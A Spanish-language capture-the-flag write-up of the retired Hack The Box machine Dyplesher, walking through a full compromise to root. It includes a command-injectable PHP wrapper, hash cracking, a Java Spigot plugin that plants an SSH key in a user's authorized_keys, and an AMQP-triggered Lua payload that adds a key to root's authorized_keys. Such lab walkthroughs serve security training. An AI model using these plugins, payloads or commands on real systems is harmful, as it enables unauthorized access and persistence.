---
title: Dyplesher
os: linux
difficulty: insane
platform: htb
date: 2026-12-10
updated: 2026-12-10
tags: [git, memcached, gogs, sqlite, spigot, amqp, lateral-movement]
image: ./dyplesher-cover.png
---

:::caution[Spoilers]
Esta máquina está retirada de HTB. Si todavía la estás resolviendo, no sigas leyendo.
:::

## Reconocimiento

En la web principal se observa el subdominio `test.dyplesher.htb`. Haciendo fuzzing
de directorios en ese subdominio aparece un `.git` expuesto (aunque el listado
directo esté en `Forbidden`).

Para enumerarlo de todas formas se usa [`git_dumper.py`](https://github.com/arthaud/git-dumper),
que reconstruye el repositorio a partir de los objetos sueltos:

```bash
python3 git_dumper.py http://test.dyplesher.htb/.git/ ./dump
```

Entre el contenido recuperado aparecen credenciales que funcionan contra el
servicio **memcached**.

## Acceso inicial

### Memcached a ciegas

Con `memccat` se puede comprobar el acceso con las credenciales encontradas:

```bash
memccat --binary --username felamos --password zxcvbnm --servers 10.129.9.62 something
```

El problema es que no conocemos los *keys* (values) válidos de memcached. Para
no tener que adivinarlos a mano, se monta un wrapper local en PHP que ejecuta
`memccat` con el value que le pasemos por GET, y se fuzzea ese parámetro:

```bash
sudo php -S 127.0.0.1:80
```

```php
<?php
  system('memccat --binary --username felamos --password zxcvbnm --servers 10.129.9.62 ' . $_GET['cmd']);
?>
```

```bash
wfuzz -c --hw=0 \
  -w /usr/share/seclists/Discovery/Web-Content/raft-small-words-lowercase.txt \
  -u http://127.0.0.1/?cmd=FUZZ
```

Así se descubren los *keys* con contraseñas hasheadas. Con `hash-identifier` se
confirma que son **bcrypt `$2*$`** (Blowfish/Unix), y con hashcat:

```bash
hashcat -m 3200 hashes /usr/share/wordlists/rockyou.txt
```

### De Gogs a un repositorio privado

Las contraseñas crackeadas son válidas en **Gogs**. Lo primero que se piensa es
en Git Hooks, pero el camino real es otro: la cuenta tiene acceso a un
repositorio llamado `backup`.

Dentro hay varios archivos, entre ellos un `.bundle`:

```bash
git clone file.bundle directorio-local
```

Explorando el histórico aparece una base de datos SQLite con un hash más:

```bash
sqlite3 users.db
.schema
.tables
.headers on
select * from users;
```

Se craquea esa contraseña y con ella se entra al panel de un dashboard que
permite subir **plugins**.

## De usuario a MinatoTW: plugin malicioso

El panel acepta plugins de un servidor tipo Spigot/Bukkit (Minecraft). La idea
es escribir uno que, al cargarse, inyecte nuestra clave pública SSH en el home
del usuario del servidor.

Preparamos el entorno y la estructura del proyecto Maven:

```bash
sudo apt install maven
ssh-keygen -t rsa -f ~/.ssh/id_rsa -N ""
```

```text
MiPlugin/
├── pom.xml
└── src/
    └── main/
        ├── java/
        │   └── pwn/
        │       └── snowscan/
        │               └── plugin/
        │                   └── main.java
        └── resources/
            └── plugin.yml
```

**`main.java`** — al activarse el plugin, escribe nuestra clave pública en
`authorized_keys` del usuario dueño del servidor (`MinatoTW`):

```java
package pwn.snowscan.plugin;

import java.io.*;
import org.bukkit.*;
import org.bukkit.plugin.java.JavaPlugin;

public class main extends JavaPlugin {
    @Override
    public void onEnable() {
        Bukkit.getServer().getLogger().info("Plugin cargado...");
        try {
            // Debe ser el home del usuario dueño del server (MinatoTW)
            FileWriter myWriter = new FileWriter("/home/MinatoTW/.ssh/authorized_keys");
            myWriter.write("ssh-rsa AAAA... kali@kali"); // tu clave pública
            myWriter.close();
            Bukkit.getServer().getLogger().info("Clave escrita correctamente.");
        } catch (IOException e) {
            Bukkit.getServer().getLogger().info("Error al escribir.");
            e.printStackTrace();
        }
    }
}
```

**`plugin.yml`**:

```yaml
name: MiPlugin
main: pwn.snowscan.plugin.main
version: 1.0
author: TuNombre
```

**`pom.xml`** (dependencia de la API de Bukkit/Spigot que usa el servidor):

```xml
<project xmlns="http://maven.apache.org/POM/4.0.0">
    <modelVersion>4.0.0</modelVersion>
    <groupId>pwn.snowscan</groupId>
    <artifactId>MiPlugin</artifactId>
    <version>1.0</version>
    <properties>
        <maven.compiler.source>1.8</maven.compiler.source>
        <maven.compiler.target>1.8</maven.compiler.target>
    </properties>
    <dependencies>
        <dependency>
            <groupId>org.spigotmc</groupId>
            <artifactId>spigot-api</artifactId>
            <version>1.16.5-R0.1-SNAPSHOT</version>
            <scope>provided</scope>
        </dependency>
    </dependencies>
    <repositories>
        <repository>
            <id>spigot-repo</id>
            <url>https://hub.spigotmc.org/nexus/content/repositories/snapshots/</url>
        </repository>
    </repositories>
</project>
```

Se compila y se obtiene el `.jar`:

```bash
mvn clean package
```

En el panel, sección **Reload Plugin → Load**, se carga `MiPlugin` (el nombre
definido en `plugin.yml`). Tras el reload, la clave ya está en
`authorized_keys`:

```bash
ssh -i ~/.ssh/id_rsa MinatoTW@dyplesher.htb
```

## Movimiento lateral: de MinatoTW a felamos

El usuario `MinatoTW` pertenece al grupo `wireshark`, lo que permite capturar
tráfico local:

```bash
dumpcap -i lo -w captura
```

En la captura aparecen credenciales válidas para `felamos`.

## Escalada a root

Hay un script que da la pista: un proceso descarga, vía URL, un "plugin" y lo
ejecuta con privilegios máximos. En la misma captura de tráfico (ya como
`MinatoTW`) aparecen credenciales adicionales de otro usuario, `yuntao`.

El mecanismo que permite inyectar esa URL es **AMQP**. Se usa la herramienta
[`amqp-publish`](https://github.com/selency/amqp-publish) para publicar un
mensaje que apunte a nuestro propio payload.

Como hay un firewall que bloquea transferencias directas (wget/python3), se
sube la herramienta por `scp`, apoyándose en el acceso SSH que ya se tiene:

```bash
scp amqp-publish.linux-amd64 felamos@dyplesher.htb:/tmp/amqp-publish
```

El payload (`pwn.lua`) que el proceso va a ejecutar en el objetivo:

```lua
os.execute("mkdir -p /root/.ssh")
os.execute("echo 'ssh-rsa AAAA... kali@kali' >> /root/.ssh/authorized_keys")
```

Se sirve ese archivo con un servidor HTTP simple:

```bash
python3 -m http.server 8080
```

Y se publica el mensaje AMQP con la URL del payload:

```bash
/tmp/amqp-publish \
  --uri="amqp://yuntao:EashAnicOc3Op@127.0.0.1:5672/" \
  --exchange="" \
  --routing-key="plugin_data" \
  --body="http://127.0.0.1:8080/pwn.lua"
```

Cuando el proceso privilegiado recoge el mensaje y ejecuta el Lua, nuestra
clave queda en `/root/.ssh/authorized_keys`:

```bash
ssh -i ~/.ssh/id_rsa root@dyplesher.htb
```

## Resumen de la cadena

1. `.git` expuesto → dump con `git_dumper.py` → credenciales de memcached.
2. Fuzzing de *keys* de memcached vía wrapper PHP → hashes bcrypt → crackeo.
3. Credenciales válidas en Gogs → repo `backup` → `.bundle` → SQLite → otro hash.
4. Panel de plugins → plugin Java malicioso → clave SSH como `MinatoTW`.
5. Grupo `wireshark` → sniffing local → credenciales de `felamos`.
6. AMQP (`amqp-publish`) → inyección de payload Lua → clave SSH como `root`.
